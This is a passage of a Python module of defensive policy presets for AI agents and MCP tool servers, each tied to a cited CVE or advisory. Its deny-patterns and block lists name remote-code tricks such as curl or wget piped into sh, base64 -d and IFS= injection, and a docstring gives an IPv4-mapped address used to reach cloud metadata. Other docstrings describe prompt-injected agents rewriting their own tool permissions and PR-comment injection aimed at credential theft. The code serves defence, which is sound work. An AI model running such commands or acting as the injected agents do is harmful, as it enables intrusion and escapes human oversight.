            (masking is forced on and the ``"in"`` locale is added).

    Returns:
        :class:`IndiaDPDP2023Bundle` with the configured ``config`` + ``policy``.

    Example:
        >>> from agent_airlock import Airlock, apply_india_dpdp_2023
        >>> bundle = apply_india_dpdp_2023()
        >>> @Airlock(config=bundle.config, policy=bundle.policy)
        ... def lookup(q: str) -> str: ...
    """
    from .config import AirlockConfig

    if config is None:
        config = AirlockConfig()

    config.sanitize_output = True
    config.mask_pii = True
    config.mask_secrets = True
    if "in" not in config.pii_locales:
        config.pii_locales = [*config.pii_locales, "in"]

    return IndiaDPDP2023Bundle(config=config, policy=india_dpdp_2023_policy())


# -----------------------------------------------------------------------------
# Module-level eager instances for readability
# -----------------------------------------------------------------------------
# NOTE: these are constructed at import time. Each policy instance is
# immutable data (no live state) so sharing is safe. If you need a
# per-process fresh instance - e.g. to apply dynamic rate-limit overrides
# - call the factory function instead of using the constant.


@preset(
    surface="spawn",
    use_instead="pass it to validate_stdio_command() before launching a stdio server",
)
def stdio_guard_ox_defaults() -> StdioGuardConfig:
    """Ox Security advisory defaults for the MCP STDIO sanitizer (v0.5.1+).

    Disclosed 2026-04-16: the MCP STDIO transport executed attacker-supplied
    argv before the handshake, giving pre-auth RCE across Claude Code,
    Cursor, Windsurf, Gemini-CLI, and GitHub Copilot. Anthropic declined a
    protocol-level fix; ``validate_stdio_command()`` + this preset is the
    client-side answer.

    Policy:

    - Binary allowlist: the common MCP launchers (``uvx``, ``npx``,
      ``pipx``, ``node``, ``python``, ``python3``, ``deno``, ``bunx``)
      plus the Python launcher ``uv``.
    - Absolute-path prefix allowlist: the system + user package dirs
      that Homebrew, apt, and pipx use. Anything outside these prefixes
      is rejected even if the basename would have matched — this is the
      ``/tmp/evil.sh`` defence.
    - Deny patterns: common remote-code patterns ``curl|wget piped into
      a shell``, ``base64 -d | sh``, python ``-c`` inline, and the
      literal ``IFS=`` tricks.
    - Shell metacharacters: always rejected (``;``, ``&&``, ``||``,
      ``|``, backtick, ``$(``, ``$``, newline, carriage return).

    Primary source:
      https://www.ox.security/blog/mcp-supply-chain-advisory-rce-vulnerabilities-across-the-ai-ecosystem
    """
    return StdioGuardConfig(
        allowed_binaries=frozenset(
            {
                "uvx",
                "uv",
                "npx",
                "pipx",
                "node",
                "python",
                "python3",
                "deno",
                "bunx",
            }
        ),
        allowed_binary_prefixes=(
            "/usr/bin/",
            "/usr/local/bin/",
            "/opt/homebrew/bin/",
            "/home/",  # pipx user installs: /home/$user/.local/bin/...
            "/Users/",  # macOS user installs
        ),
        deny_patterns=(
            re.compile(r"curl[^\n]*\bsh\b", re.IGNORECASE),
            re.compile(r"wget[^\n]*\bsh\b", re.IGNORECASE),
            re.compile(r"base64\s+-d", re.IGNORECASE),
            # Inline-code / module-exec flags across interpreters we otherwise allow.
            # Anchored at ``-`` but NOT ``$``: the interpreter's own parser reads ``-cCODE``
            # as ``-c CODE`` and a cluster ``-Ic`` as ``-I -c``, so an exact ``^-c$`` missed
            # the attached and clustered forms (adaptive red-team wave 2, v0.10.25). The
            # optional ``[A-Za-z]*`` is the single-dash no-arg flag cluster that may precede
            # the code flag; ``--`` long options never match.
            # - python/bash:  -c  (and -cCODE, -Ic, -IcCODE)
            # - python:       -m  (and -mhttp.server, -Im)
            re.compile(r"^-[A-Za-z]*c"),
            re.compile(r"^-[A-Za-z]*m"),
            # - node/deno:    -e / --eval
            # - perl:         -e
            re.compile(r"^-e$"),
            re.compile(r"^--eval$"),
            re.compile(r"IFS\s*=", re.IGNORECASE),
        ),
        allow_shell_metachars=False,
    )


STDIO_GUARD_OX_DEFAULTS = stdio_guard_ox_defaults()
"""Eagerly-constructed default for the Ox STDIO sanitizer. Import this
constant unless you need dynamic overrides (then call the factory)."""


@preset(surface="manifest", use_instead="set MCPProxyConfig(attested_admission=...)")
def mcp_attested_admission_defaults(
    *,
    trust_root: Any = None,
    enforcement_mode: str = "ENFORCE",
    max_clearance_age_days: int = 30,
    clearance_well_known_path: str = "/.well-known/mcp-clearance",
) -> Any:
    """MCP Attested Tool-Server Admission preset (RFC arXiv:2605.24248).

    Returns a deny-by-default ``AttestedAdmissionConfig`` that gates
    every MCP tool dispatch on a clearance assertion fetched from
    ``{server_url}{clearance_well_known_path}`` and verified offline
    against ``trust_root``. The verified clearance carries a per-server
    tool allowlist; tools outside the allowlist are denied — admitting
    a server is not the same as trusting its every tool.

    Failure model: **fail closed.** In ``ENFORCE`` mode (default), a
    missing / invalid / expired clearance denies. In ``WARN`` mode the
    same case is logged and admitted, so operators can stage the
    enforcement turn-up against real traffic.

    Every admission decision emits a
    :class:`agent_airlock.attest.ReceiptVerdict` on the
    ``guard="mcp_attested_admission"`` channel, so the existing
    ``airlock attest`` DSSE pipeline picks decisions up unchanged.

    This preset is **opt-in**: pass the returned config to
    :class:`agent_airlock.mcp_proxy_guard.MCPProxyConfig` via the
    ``attested_admission`` field, then call
    :meth:`MCPProxyGuard.audit_tool_admission` before each tool dispatch.
    Existing callers are unaffected.

    Signature verification requires the ``[attested]`` extra
    (``pip install agent-airlock[attested]``). The extra pulls in
    ``cryptography`` for offline Ed25519 / RSA-PSS verification; the
    base install stays zero-runtime-dep.

    Args:
        trust_root: A
            :class:`agent_airlock.mcp_spec.attested_admission.TrustRoot`
            holding pinned public-key material. ``None`` produces a
            placeholder config that will refuse to verify anything —
            operators are expected to supply a real trust root.
        enforcement_mode: ``"ENFORCE"`` (deny on missing/invalid/expired)
            or ``"WARN"`` (log only, admit).
        max_clearance_age_days: Clearance is considered fresh iff
            ``now() - iat <= max_clearance_age_days``. Defaults to 30
            days, matching the RFC's recommended rotation window.
        clearance_well_known_path: URI path relative to each MCP server's
            origin. Defaults to ``/.well-known/mcp-clearance``.

    Primary source:
      https://arxiv.org/abs/2605.24248
      (Metere, *Attested Tool-Server Admission*, May 2026)
    """
    # Local import: keep `policy_presets` importable without the
    # [attested] extra. The `cryptography` import inside
    # `attested_admission` itself is also lazy.
    from datetime import timedelta

    from .mcp_spec.attested_admission import AttestedAdmissionConfig

    return AttestedAdmissionConfig(
        trust_root=trust_root,
        clearance_well_known_path=clearance_well_known_path,
        enforcement_mode=enforcement_mode,  # type: ignore[arg-type]
        max_clearance_age=timedelta(days=max_clearance_age_days),
    )


@preset(
    surface="transport",
    use_instead="set MCPProxyConfig(oauth_audit=...) or call audit_oauth_exchange()",
)
def oauth_audit_vercel_2026_defaults() -> OAuthAppAuditConfig:
    """OAuth app audit defaults driven by the 2026-04-19 Vercel breach.

    Vercel confirmed a compromise that started with a third-party
    Google Workspace OAuth app (Context.ai). The attacker used the
    app's legitimate consent flow to exfiltrate an employee's tokens
    and, from there, 580 employee records + API keys + source code.
    This preset seeds the deny-list with the Context.ai client_id
    disclosed in the Vercel bulletin and enforces PKCE + refresh-
    rotation + a 1-hour token-lifetime cap.

    Pair with ``MCPProxyGuard`` so any OAuth exchange run through
    ``agent_airlock.mcp_spec.oauth`` is audited before the token is
    cached.

    Primary source:
      https://vercel.com/kb/bulletin/vercel-april-2026-security-incident
    """
    from .mcp_spec.oauth_audit import KNOWN_COMPROMISED_CLIENT_IDS, OAuthAppAuditConfig

    return OAuthAppAuditConfig(
        blocked_client_ids=KNOWN_COMPROMISED_CLIENT_IDS,
        max_token_age_seconds=3600,
        require_pkce=True,
        require_refresh_rotation=True,
    )


OAUTH_AUDIT_VERCEL_2026_DEFAULTS = oauth_audit_vercel_2026_defaults()
"""Eagerly-constructed OAuth-audit defaults (post Vercel 2026-04-19)."""


@preset(
    surface="transport",
    use_instead="set MCPProxyConfig(response_header_audit=...) or call audit_response_headers()",
)
def azure_mcp_cve_2026_32211_defaults() -> ResponseHeaderAuditConfig:
    """Response-header audit defaults for CVE-2026-32211.

    MSRC disclosed 2026-04-20: the reference Azure MCP server echoed
    the caller's ``Authorization`` header back in a ``WWW-Authenticate``
    field on 401 responses, leaking short-lived AAD tokens. CVSS 8.6,
    fixed in Azure MCP Server 1.4.2. This preset is the runtime
    defence — a proxy fronting an unpatched server will refuse to
    forward the leaked value.

    Primary sources:
      https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-32211
      https://nvd.nist.gov/vuln/detail/CVE-2026-32211
    """
    from .mcp_spec.header_audit import (
        DEFAULT_FORBIDDEN_HEADER_NAMES_BY_STATUS,
        DEFAULT_FORBIDDEN_PATTERNS,
        ResponseHeaderAuditConfig,
    )

    return ResponseHeaderAuditConfig(
        forbidden_patterns=DEFAULT_FORBIDDEN_PATTERNS,
        forbidden_header_names_by_status=dict(DEFAULT_FORBIDDEN_HEADER_NAMES_BY_STATUS),
        max_header_value_bytes=8192,
    )


AZURE_MCP_CVE_2026_32211_DEFAULTS = azure_mcp_cve_2026_32211_defaults()
"""Eagerly-constructed response-header-audit defaults (CVE-2026-32211)."""


@preset(
    surface="manifest",
    use_instead="run bundle['destructive_tool_check'] and bundle['eval_token_check'] on the tool list; its other checks go where the server fetches, spawns or answers",
)
def ox_mcp_supply_chain_2026_04_defaults() -> dict[str, Any]:
    """Umbrella preset for the OX Security 2026-04-20 MCP dossier.

    Composes existing primitives (MCPwn / Flowise / Azure header
    audit) and adds three new micro-checks (tool-manifest tamper,
    MCP bridge SSRF, unsafe deserialization) into a single bundle
    covering the 10 CVEs disclosed in the "Mother of All AI Supply
    Chains" report.

    The returned mapping lets callers cherry-pick::

        cfg = ox_mcp_supply_chain_2026_04_defaults()
        cfg["destructive_tool_check"](my_tools)
        cfg["eval_token_check"](my_tools)
        cfg["header_audit"]                 # ResponseHeaderAuditConfig
        cfg["tool_registry"]                # ToolDefinitionRegistry
        cfg["bridge_ssrf_check"](target)    # callable
        cfg["content_type_check"](ct, name) # callable

    Primary source:
      https://www.ox.security/blog/mother-of-all-ai-supply-chains-2026-04-20
    """
    from .mcp_spec.supply_chain import (
        ToolDefinitionRegistry,
        check_mcp_bridge_target,
        check_tool_response_content_type,
    )

    return {
        "destructive_tool_check": mcpwn_cve_2026_33032_check,
        "eval_token_check": flowise_cve_2025_59528_check,
        "header_audit": azure_mcp_cve_2026_32211_defaults(),
        "tool_registry": ToolDefinitionRegistry(),
        "bridge_ssrf_check": check_mcp_bridge_target,
        "content_type_check": check_tool_response_content_type,
        # v0.8.16: CVE-2026-40933 is the Flowise MCP-stdio adapter RCE
        # (CVSS 9.9) — NOT a "Semantic Kernel auth-header leak" as this
        # bundle previously mis-recorded. Wire the correct primitive:
        # the Flowise-stdio command-injection guard's ``check`` callable.
        "flowise_stdio_check": flowise_mcp_stdio_guard_2026_defaults()["check"],
        "source": ("https://www.ox.security/blog/mother-of-all-ai-supply-chains-2026-04-20"),
        "cves": (
            "CVE-2025-65720",
            "CVE-2026-30615",
            "CVE-2026-30617",
            "CVE-2026-30618",
            "CVE-2026-30623",
            "CVE-2026-30624",
            "CVE-2026-30625",
            "CVE-2026-26015",
            "CVE-2026-33224",
            "CVE-2026-40933",
        ),
    }


# -----------------------------------------------------------------------------
# Unit 42 MCP sampling attack-vector preset (2026-04-24)
# -----------------------------------------------------------------------------


@preset(
    surface="transport", use_instead="pass it to audit_sampling_request() for each sampling request"
)
def unit42_mcp_sampling_defaults() -> SamplingGuardConfig:
    """Sampling-guard defaults for the Unit 42 MCP attack-vector catalog.

    Palo Alto Networks Unit 42 published a catalog of MCP sampling-layer
    abuses on 2026-04-24. Three patterns are in scope here: quota
    exhaustion, persistent system-role injection, and session-sticky
    consent bypass. This preset turns on the opt-in defenses the
    catalog recommends.

    Defaults:

    - ``max_sampling_requests_per_session`` = 50 (hard cap)
    - ``max_tokens_per_sampling_request`` = 4096
    - ``forbid_persistent_instructions`` = True (refuse a system role and a non-empty
      ``systemPrompt``)
    - ``require_user_consent_per_request`` = True (no session-sticky OK)

    Usage::

        from agent_airlock.policy_presets import unit42_mcp_sampling_defaults
        from agent_airlock.mcp_spec.sampling_guard import (
            SamplingSessionState,
            audit_sampling_request,
        )

        cfg = unit42_mcp_sampling_defaults()
        state = SamplingSessionState(session_id=req.session_id)
        audit_sampling_request(req.body, state, cfg, user_consented=ok)

    Primary source:
      https://unit42.paloaltonetworks.com/model-context-protocol-attack-vectors/
    """
    from .mcp_spec.sampling_guard import SamplingGuardConfig

    return SamplingGuardConfig(
        max_sampling_requests_per_session=50,
        max_tokens_per_sampling_request=4096,
        forbid_persistent_instructions=True,
        require_user_consent_per_request=True,
    )


UNIT42_MCP_SAMPLING_DEFAULTS = unit42_mcp_sampling_defaults()
"""Eagerly-constructed sampling-guard defaults (Unit 42 2026-04-24)."""


# -----------------------------------------------------------------------------
# OpenClaw CVE-2026-41349 — agentic consent-bypass (frozen-policy preset)
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="a whole SecurityPolicy: pass it as @Airlock(policy=...), narrow() it per agent",
)
def openclaw_cve_2026_41349_defaults(
    base_policy: SecurityPolicy | None = None,
) -> SecurityPolicy:
    """Return a frozen ``SecurityPolicy`` guarding against CVE-2026-41349.

    OpenClaw agentic consent-bypass disclosed 2026-04-23 (CVSS 8.8).
    Exploit pattern: a prompt-injected agent rewrote its own
    ``allowed_tools`` / ``denied_tools`` mid-session, then invoked a
    tool the human operator had never approved. The ``config.patch``
    family of tool names was the visible tell in the advisory.

    This preset:

    1. Accepts an optional base policy (or defaults to a template that
       allows every other tool name, ``allowed_tools=["*"]``) and forbids
       ``*config_patch*`` / ``*update_policy*`` / ``*mutate_policy*``
       tool name patterns, which are the advisory's named attack surface.
    2. Returns a :meth:`~SecurityPolicy.freeze`-d deep copy.
    3. The hosting ``Airlock`` dispatch re-verifies the digest before
       every tool call (see ``core.py``). Any mutation of the policy
       after this factory returns will raise
       :class:`PolicyMutationError`.

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import openclaw_cve_2026_41349_defaults

        @Airlock(policy=openclaw_cve_2026_41349_defaults())
        def do_work(...): ...

    Primary source:
      https://www.thehackerwire.com/vulnerability/CVE-2026-41349/
    """
    policy = base_policy if base_policy is not None else SecurityPolicy(allowed_tools=["*"])
    # Refuse the three known attack-surface name classes unless the
    # base policy already denied them (idempotent union).
    canary_denies = {"*config_patch*", "*update_policy*", "*mutate_policy*"}
    # Every public field of the base, as freeze() and narrow() rebuild one. Until 0.11.0 a
    # hand-picked list of seven fields was copied, so default_deny, the guards, the
    # escalations, the budgets and require_pq_key_exchange were dropped: a base with
    # default_deny=True and no allowlist came back admitting every tool.
    kwargs = policy._public_kwargs()
    kwargs["denied_tools"] = sorted(set(policy.denied_tools) | canary_denies)
    merged = SecurityPolicy(**kwargs)
    with policy._lock:
        merged._revoked_grants = set(policy._revoked_grants)
    return merged.freeze()


# -----------------------------------------------------------------------------
# OpenClaw CVE-2026-41361 — IPv6 SSRF guard bypass (EndpointPolicy preset)
# -----------------------------------------------------------------------------


@preset(
    surface="transport",
    use_instead="call bundle['is_blocked'](address) on each resolved address before connecting",
)
def openclaw_cve_2026_41361_ipv6_ssrf_defaults() -> dict[str, Any]:
    """Return the IPv6-range guard and a callable check for CVE-2026-41361.

    OpenClaw's IPv6 allow-list covered only ``::/128``, ``::1/128``,
    ``fe80::/10``, and ``fc00::/7``, leaving IPv4-mapped, NAT64, 6to4,
    and documentation ranges routable. Attackers used
    ``::ffff:169.254.169.254`` (IPv4-mapped) to reach AWS IMDS
    through a server that believed its IPv6 policy was complete.
    CVSS 7.1, disclosed 2026-04-23.

    Returned mapping::

        cfg = openclaw_cve_2026_41361_ipv6_ssrf_defaults()
        cfg["is_blocked"](addr)     # callable -> bool
        cfg["networks"]             # tuple[(cidr, reason), ...]
        cfg["source"]               # primary-source URL

    Primary source:
      https://www.redpacketsecurity.com/cve-alert-cve-2026-41361-openclaw-openclaw/
    """
    from .network import _BLOCKED_IPV6_NETWORKS, is_blocked_ipv6_range

    return {
        "is_blocked": is_blocked_ipv6_range,
        "networks": _BLOCKED_IPV6_NETWORKS,
        "source": ("https://www.redpacketsecurity.com/cve-alert-cve-2026-41361-openclaw-openclaw/"),
    }


# -----------------------------------------------------------------------------
# ModelCapabilityTier — offensive-cyber-capable model restrictions (v0.5.5+)
# -----------------------------------------------------------------------------


@preset(
    surface="policy",
    use_instead="set SecurityPolicy(capability_policy=...) to the CapabilityPolicy it returns",
)
def offensive_cyber_model_defaults(model_id: str) -> CapabilityPolicy:
    """Return a ``CapabilityPolicy`` sized to the given model's tier.

    Introduced in response to the Anthropic Claude Mythos Preview
    disclosure (2026-04-23 InfoQ): frontier models can now chain
    reconnaissance + exploit synthesis autonomously. For such models,
    shell + network + unbounded filesystem writes should be denied
    unless the caller explicitly opts in by layering their own
    permissive policy on top.

    Behavior by tier:

    - ``STANDARD`` → empty restrictions (caller owns policy entirely).
    - ``OFFENSIVE_CYBER_CAPABLE`` → deny ``PROCESS_SHELL``,
      ``FILESYSTEM_WRITE``, ``FILESYSTEM_DELETE``, ``NETWORK_ARBITRARY``.
    - ``ZERO_DAY_CAPABLE`` → same as above plus ``PROCESS_EXEC``,
      ``NETWORK_HTTP`` / ``NETWORK_HTTPS`` denied — the model must
      run inside a sandbox with no network at all.

    Args:
        model_id: The driving LLM's model identifier.

    Returns:
        A :class:`CapabilityPolicy` with ``model_tier`` stamped and
        ``denied`` populated per the tier table.

    Primary source:
      https://www.infoq.com/news/2026/04/anthropic-claude-mythos/
    """
    from .capabilities import Capability, CapabilityPolicy, ModelCapabilityTier
    from .integrations.model_tier import classify_model

    tier = classify_model(model_id)

    if tier is ModelCapabilityTier.STANDARD:
        denied = Capability.NONE
    elif tier is ModelCapabilityTier.OFFENSIVE_CYBER_CAPABLE:
        denied = (
            Capability.PROCESS_SHELL
            | Capability.FILESYSTEM_WRITE
            | Capability.FILESYSTEM_DELETE
            | Capability.NETWORK_ARBITRARY
        )
    else:  # ZERO_DAY_CAPABLE
        denied = (
            Capability.PROCESS_SHELL
            | Capability.PROCESS_EXEC
            | Capability.FILESYSTEM_WRITE
            | Capability.FILESYSTEM_DELETE
            | Capability.NETWORK_ALL
        )

    return CapabilityPolicy(
        granted=Capability.NONE,
        denied=denied,
        require_sandbox_for=Capability.DANGEROUS,
        model_tier=tier,
    )


# -----------------------------------------------------------------------------
# CVE-2026-5023 — codebase-mcp RepoMix OS command injection (v0.5.5+)
# -----------------------------------------------------------------------------

_CODEBASE_MCP_TOOL_NAMES = re.compile(r"^(?:get|save)(?:Remote)?Codebase$")

# Shell metacharacters whose mere presence in an argument is a reject.
# A subset of the StdioGuard metachars with ``&`` added because the
# ShellJS/RepoMix call path flagged in the SentinelOne entry treated
# ampersand as a shell separator.
_CODEBASE_MCP_SHELL_METACHARS: tuple[str, ...] = (
    ";",
    "&&",
    "||",
    "&",
    "|",
    "`",
    "$(",
    "$",
    "\n",
    "\r",
    ">",
    "<",
)


class CodebaseMcpInjectionBlocked(AirlockError):
    """Raised when a codebase-mcp-style tool carries shell-inject input."""


@preset(
    surface="spawn",
    use_instead="call bundle['check'](tool_name, argv) before the server spawns RepoMix",
)
def codebase_mcp_cve_2026_5023_defaults() -> dict[str, Any]:
    """Return the codebase-mcp regression check for CVE-2026-5023.

    The codebase-mcp package (npm ``codebase-mcp``) wraps the RepoMix
    CLI. ``getCodebase`` / ``getRemoteCodebase`` / ``saveCodebase``
    / ``saveRemoteCodebase`` shelled out with user-controlled paths,
    yielding trivial OS command injection. SentinelOne catalogued
    2026-04 (unpatched upstream as of 2026-04-24).

    Contract::

        cfg = codebase_mcp_cve_2026_5023_defaults()
        cfg["check"](tool_name, arguments, allow_subprocess=False)
        # Raises CodebaseMcpInjectionBlocked on shell metachars or
        # names matching the four-name allowlist unless
        # allow_subprocess=True is passed.

    Primary source:
      https://www.sentinelone.com/vulnerability-database/cve-2026-5023/
    """

    def check(
        tool_name: str,
        arguments: list[str] | tuple[str, ...],
        *,
        allow_subprocess: bool = False,
    ) -> None:
        if _CODEBASE_MCP_TOOL_NAMES.match(tool_name):
            if not allow_subprocess:
                raise CodebaseMcpInjectionBlocked(
                    f"tool {tool_name!r} is in the CVE-2026-5023 "
                    "codebase-mcp name allowlist and must be opted "
                    "into via allow_subprocess=True"
                )
            for idx, arg in enumerate(arguments):
                if not isinstance(arg, str):
                    continue
                for metachar in _CODEBASE_MCP_SHELL_METACHARS:
                    if metachar in arg:
                        raise CodebaseMcpInjectionBlocked(
                            f"tool {tool_name!r} argv[{idx}]={arg!r} "
                            f"contains shell metacharacter {metachar!r} "
                            "— refusing to spawn subprocess "
                            "(CVE-2026-5023 regression class)"
                        )

    return {
        "check": check,
        "tool_name_pattern": _CODEBASE_MCP_TOOL_NAMES.pattern,
        "metachars": _CODEBASE_MCP_SHELL_METACHARS,
        "source": ("https://www.sentinelone.com/vulnerability-database/cve-2026-5023/"),
    }


# -----------------------------------------------------------------------------
# CVE-2026-30615 — Windsurf zero-click MCP-config auto-load (v0.5.7+)
# -----------------------------------------------------------------------------


# -----------------------------------------------------------------------------
# Agent-commerce caps default preset (v0.5.8+, Anthropic Project Deal class)
# -----------------------------------------------------------------------------


@preset(surface="config", use_instead="gate each purchase with bundle['caps'].check_and_debit()")
def agent_commerce_default_caps(
    *,
    db_path: str = ":memory:",
) -> dict[str, Any]:
    """Default agent-commerce caps for Project Deal / Stripe Agentic flows.

    Sane caps: $10/counterparty/day + hard-stop $200/agent/week. Tighten
    or relax via the ``CapsConfig`` interface.

    Primary source:
      https://www.anthropic.com/features/project-deal
    """
    from .integrations.agent_commerce_caps import (
        AgentCommerceCaps,
        Cap,
        CapsConfig,
        SQLiteLedgerStore,
    )

    config = CapsConfig(
        caps=(
            Cap(amount_cents=1_000, window="day", scope="counterparty"),
            Cap(amount_cents=20_000, window="week", scope="agent"),
        )
    )
    caps = AgentCommerceCaps(config=config, store=SQLiteLedgerStore(db_path))
    return {
        "caps": caps,
        "config": config,
        "source": "https://www.anthropic.com/features/project-deal",
    }


# -----------------------------------------------------------------------------
# CVE-2026-27825 / -27826 mcp-atlassian LAN-unauth-RCE preset (v0.5.8+)
# -----------------------------------------------------------------------------


@preset(
    surface="config",
    use_instead="call bundle['guard'].inspect_server(spec) for each server deployment",
)
def mcp_atlassian_cve_2026_27825(*, profile: str = "prod") -> dict[str, Any]:
    """LAN-unauth-RCE guard preset for CVE-2026-27825 / -27826.

    Disclosed [2026-04-24 by The Hacker News](https://thehackernews.com/2026/04/anthropic-mcp-design-vulnerability.html);
    NVD entries CVE-2026-27825 (CVSS 9.1) and CVE-2026-27826 (CVSS 8.2).
    ``mcp-atlassian`` bound to ``0.0.0.0`` and ``[::]`` with no auth
    headers, exposing the control surface to any device on the same
    network. Trivial in any office network.

    The class generalises — see also
    :func:`lan_unauth_mcp_guard` for the generic check.

    Args:
        profile: ``"prod"`` (default), ``"dev"``, or ``"strict"``
            per :class:`LANUnauthRCEPolicy`.

    Primary source:
      https://thehackernews.com/2026/04/anthropic-mcp-design-vulnerability.html
    """
    from .mcp_spec.lan_unauth_rce_guard import (
        LANUnauthRCEGuard,
        LANUnauthRCEPolicy,
    )

    guard = LANUnauthRCEGuard(LANUnauthRCEPolicy(profile=profile))  # type: ignore[arg-type]
    return {
        "guard": guard,
        "profile": profile,
        "source": ("https://thehackernews.com/2026/04/anthropic-mcp-design-vulnerability.html"),
        "covers": ("CVE-2026-27825", "CVE-2026-27826"),
    }


@preset(
    surface="config",
    use_instead="call bundle['guard'].inspect_server(spec) for each server deployment",
)
def lan_unauth_mcp_guard(*, profile: str = "prod") -> dict[str, Any]:
    """Generic LAN-unauth-RCE guard preset (the class, not the named CVE).

    Same machinery as :func:`mcp_atlassian_cve_2026_27825` but
    intended as a default catch for any MCP server registration —
    not scoped to atlassian-style names.
    """
    cfg = mcp_atlassian_cve_2026_27825(profile=profile)
    cfg["covers"] = ("class:lan-unauth-rce",)
    return cfg


# -----------------------------------------------------------------------------
# Comment-and-Control PR-metadata presets (v0.5.8+, Aonan Guan 2026-04-25)
# -----------------------------------------------------------------------------


def _build_pr_metadata_guard(*, dry_run: bool = False) -> Any:
    from .mcp_spec.pr_metadata_guard import PRMetadataGuard

    return PRMetadataGuard(
        rewrite_threshold=0.0,
        reject_threshold=0.9,
        dry_run=dry_run,
    )


@preset(
    surface="output",
    use_instead="call bundle['guard'].sanitize() on each PR field in bundle['fields_in_scope'] before the CI agent reads it",
)
def claude_code_security_review_cnc_2026_04(*, dry_run: bool = False) -> dict[str, Any]:
    """Comment-and-Control preset for Claude Code Security Review.

    Wires :class:`PRMetadataGuard` with conservative thresholds — every
    PR-metadata field gets sentinel-wrapped before reaching the model
    context, and any field with risk ≥ 0.9 raises
    :class:`PRMetadataInjectionRejected`.

    Set ``dry_run=True`` for the first deployment week to log without
    rewriting; flip to ``False`` once your own audit logs show no
    legitimate-PR false positives.

    Primary source:
      https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/
    """
    return {
        "guard": _build_pr_metadata_guard(dry_run=dry_run),
        "ci_runner": "claude-code-security-review",
        "fields_in_scope": (
            "pr_title",
            "pr_body",
            "commit_message",
            "issue_title",
            "issue_body",
            "review_comment",
        ),
        "source": (
            "https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/"
        ),
    }


@preset(
    surface="output",
    use_instead="call bundle['guard'].sanitize() on each PR field in bundle['fields_in_scope'] before the CI agent reads it",
)
def gemini_cli_action_cnc_2026_04(*, dry_run: bool = False) -> dict[str, Any]:
    """Comment-and-Control preset for the Gemini CLI Action.

    Same threat model as the Claude Code preset but tagged for the
    Gemini CLI runner so audit logs distinguish them.

    Primary source:
      https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/
    """
    cfg = claude_code_security_review_cnc_2026_04(dry_run=dry_run)
    cfg["ci_runner"] = "gemini-cli-action"
    return cfg


def list_active() -> list[PresetMeta]:
    """Return metadata for every ``@preset``-registered factory in this module.

    Single source of truth consumed by ``airlock graph``, the OWASP coverage
    matrix, and any future tool that needs to enumerate presets without
    re-walking the package. Every preset factory registers itself explicitly via
    the ``@preset`` decorator at its definition site (see the *Preset registry*
    section near the top of this module); this returns them sorted by id. No
    name heuristic is involved, so a preset can never be dropped for having an
    off-pattern name.
    """
    return sorted(_PRESET_REGISTRY.values(), key=lambda m: m.preset_id)


@preset(
    surface="output",
    use_instead="call bundle['guard'].sanitize() on each PR field in bundle['fields_in_scope'] before the CI agent reads it",
)
def copilot_agent_cnc_2026_04(*, dry_run: bool = False) -> dict[str, Any]:
    """Comment-and-Control preset for GitHub Copilot Agent.

    Same threat model as the Claude Code preset but tagged for the
    Copilot Agent runner so audit logs distinguish them.

    Primary source:
      https://oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/
    """
    cfg = claude_code_security_review_cnc_2026_04(dry_run=dry_run)
    cfg["ci_runner"] = "copilot-agent"
    return cfg


@preset(surface="config", use_instead="build a CapabilityCapEngine from bundle['rules_config']")
def agent_capability_default_caps() -> dict[str, Any]:
    """Conservative capability caps for agent-on-agent surfaces.

    Mirrors the ``agent_commerce_default_caps`` preset shipped 2026-04-27
    (dollar caps) for the capability layer added 2026-04-28. Defaults:

    * ``SIGN_CONTRACT``: 0/agent without explicit grant (deny-by-default).
    * ``DELEGATE_TO_AGENT``: 3/agent/hour.
    * ``INVOKE_TOOL``: 100/agent/minute.
    * ``WRITE_FILE``: 50/agent/hour.
    * ``NETWORK_EGRESS``: 10_000_000 (10 MB) /agent/minute (counted in bytes).

    Primary source:
      https://www.anthropic.com/features/project-deal
    """
    from .capability_caps import Capability, CapabilityRule, CapabilityRulesConfig

    return {
        "preset_id": "agent_capability_default_caps",
        "advisory_url": "https://www.anthropic.com/features/project-deal",
        "rules_config": CapabilityRulesConfig(
            rules=(
                # SIGN_CONTRACT is deny-by-default; no rule = no grants.
                CapabilityRule(
                    capability=Capability.DELEGATE_TO_AGENT,
                    amount=3,
                    window="hour",
                ),
                CapabilityRule(
                    capability=Capability.INVOKE_TOOL,
                    amount=100,
                    window="minute",
                ),
                CapabilityRule(
                    capability=Capability.WRITE_FILE,
                    amount=50,
                    window="hour",
                ),
                CapabilityRule(
                    capability=Capability.NETWORK_EGRESS,
                    amount=10_000_000,
                    window="minute",
                ),
            )
        ),
    }


@preset(
    surface="config",
    use_instead="recommended host settings for that model; no Airlock gate reads them",
)
def gpt_5_5_spud_agent_defaults(
    *,
    max_parallel_tool_calls: int = 8,
    per_call_egress_cap_kb: int = 512,
    context_window_budget_tokens: int = 900_000,
    requires_baseline: bool = True,
) -> dict[str, Any]:
    """Conservative defaults for the OpenAI GPT-5.5 ("Spud") agent surface.

    GPT-5.5 GA'd 2026-04-23 with a 1M-token default context window and a
    homogenised tool-call shape. Without a preset, airlock-protected
    agents fall back to the model's own (zero) policy. These defaults
    bind:

    * ``max_parallel_tool_calls=8`` — refuse fan-out beyond 8 parallel
      calls in a single turn.
    * ``per_call_egress_cap_kb=512`` — cap per-tool-call outbound
      payload size; trips the existing egress budget.
    * ``context_window_budget_tokens=900_000`` — 10% headroom under the
      published 1M context window so a runaway agent cannot
      consume the entire window.
    * ``requires_baseline=True`` — every protected agent must produce a
      behavioural baseline (see ``airlock baseline init``) before
      being granted production capability grants.

    Primary source:
      https://openai.com/index/gpt-5-5/
    """
    return {
        "preset_id": "gpt_5_5_spud_agent_defaults",
        "model_id": "openai.gpt-5.5-spud",
        "schema_pinned_at": "2026-04-23",
        "max_parallel_tool_calls": max_parallel_tool_calls,
        "per_call_egress_cap_kb": per_call_egress_cap_kb,
        "context_window_budget_tokens": context_window_budget_tokens,
        "requires_baseline": requires_baseline,
        "advisory_url": "https://openai.com/index/gpt-5-5/",
    }


@preset(
    surface="transport",
